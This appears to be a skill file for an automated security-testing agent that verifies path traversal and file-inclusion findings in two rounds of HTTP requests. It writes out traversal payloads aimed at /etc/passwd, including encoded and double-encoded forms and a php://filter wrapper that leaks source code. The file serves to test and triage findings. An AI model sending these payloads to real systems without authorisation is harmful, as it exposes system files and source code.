---
name: path-traversal
version: 1.0.0
description: Verify path traversal / LFI / RFI by re-testing file-path parameters with traversal payloads and a benign baseline http_request probe
triggers:
  type:
    - injection
    - information_disclosure
  owasp:
    - "API8:2023 - Security Misconfiguration"
  url_pattern: "(?i)(file|path|page|template|doc|download|include|src|resource)=\\w+"
---

# Path Traversal / LFI / RFI

## Applies when
- `candidate.type` ∈ `{injection, information_disclosure}` AND the candidate URL carries a file-path parameter (`file`, `path`, `page`, `template`, `doc`, `download`, `include`, `src`, `resource`)
- `candidate.owasp_category` is `API8:2023 - Security Misconfiguration` (closest enum match — traversal often surfaces as misconfig)
- The endpoint echoes, includes, or returns file contents based on a user-controlled path

## Required evidence
- **File content markers** in the response: `root:x:0:0:` (Linux `/etc/passwd`), `[extensions]` / `MIME` (Windows `win.ini`), base64-decoded source from `php://filter`, raw PHP source beginning with `<?php`, or any read of a sensitive binary/text file the caller should not see.
- Reflection of `../../../etc/passwd` as TEXT in the response is NOT proof — that is just string concatenation. Look for actual file content the server *evaluated* or *returned*.
- For RFI: out-of-band callback (DNS / HTTP hit on a collaborator URL) is the strongest signal. Without OAST, RFI is weak.
- Mass-PII dump (e.g. dumping an entire customer database via LFI) is out of scope — redact in evidence.

## Probe recipe (≤ 2 rounds)

### Round 1 — traversal payload
Send the candidate request with a classic traversal payload in the file/path parameter. Use the query-string form so it is a direct swap, not a method change.

```python
http_request(
    method="GET",
    url="https://api.target/api/load?file=../../../etc/passwd",
    authenticated=True,
    token_name="default",
)
```

Variant payloads if R1 is blocked (double encoding, wrapper chains):

```python
# URL-encoded
http_request(method="GET", url="https://api.target/api/load?file=..%2f..%2f..%2fetc%2fpasswd")

# Double-encoded (some servers decode twice)
http_request(method="GET", url="https://api.target/api/load?file=..%252f..%252f..%252fetc%252fpasswd")

# PHP filter base64 (leaks source without executing)
http_request(method="GET", url="https://api.target/api/load?file=php://filter/convert.base64-encode/resource=index.php")
```

What to look for: a line beginning with `root:x:0:0:` (decoded passwd), or any base64 string whose decoded content begins with `<?php`.

### Round 2 — negative control (benign baseline)
Send the same endpoint with a known-safe file. The response should be the expected file content (or a 404), NOT the traversal payload text.

```python
http_request(
    method="GET",
    url="https://api.target/api/load?file=readme.txt",
    authenticated=True,
    token_name="default",
)
```

A working negative control returns normal file content (or a 404 if the file does not exist). If R2 also echoes back `../../../etc/passwd` as text, the endpoint is just reflecting the parameter — not actually reading a file — and the finding is `rejected`.

## Worked example

```python
# Round 1 — traversal
http_request(method="GET", url="https://api.target/api/load?file=../../../etc/passwd")
# Observation: status=200, body begins with "root:x:0:0:root:/root:/bin/bash\n..."

add_note(key="r1_marker", value="root:x:0:0: present")

# Round 2 — benign baseline
http_request(method="GET", url="https://api.target/api/load?file=readme.txt")
# Observation: status=200, body is plain readme content — no traversal marker.

# Both bodies compared → only R1 contains the passwd marker → confirm.
```

## Decision shortcut
- **R1 contains `root:x:0:0:` or other file-content marker AND R2 returns expected benign content** → `submit_verdict(verdict="confirmed", rationale="traversal payload returned /etc/passwd contents; benign baseline returned expected content", evidence=<R1 body excerpt>)`
- **R1 echoes the payload as text AND R2 echoes the payload as text** → `submit_verdict(verdict="rejected", rationale="endpoint reflects the file parameter as text; no file read occurred", evidence=<both bodies>)`
- **R1 returns 200 but the body is empty / truncated / error-wrapped** → `submit_verdict(verdict="inconclusive", rationale="traversal returned 200 but no clear file-content marker; cannot distinguish from generic error page", evidence=<R1 body>)`
- **R1 returns 400 / 403 / 404** → `submit_verdict(verdict="rejected", rationale="server rejected the traversal payload", evidence=<R1 status>)`

## Out of scope
- Remote Code Execution via file upload — different payload shape and a different evidence class (command execution, not file read).
- SSRF via `file:///etc/passwd` URL schemes — see `ssrf` skill; SSRF evidence rules (OAST callback or definitive internal-only response) apply.
- Reading server-side secrets from a path-controlled endpoint where the path itself is NOT user-controlled (insider / SSRF scenario).
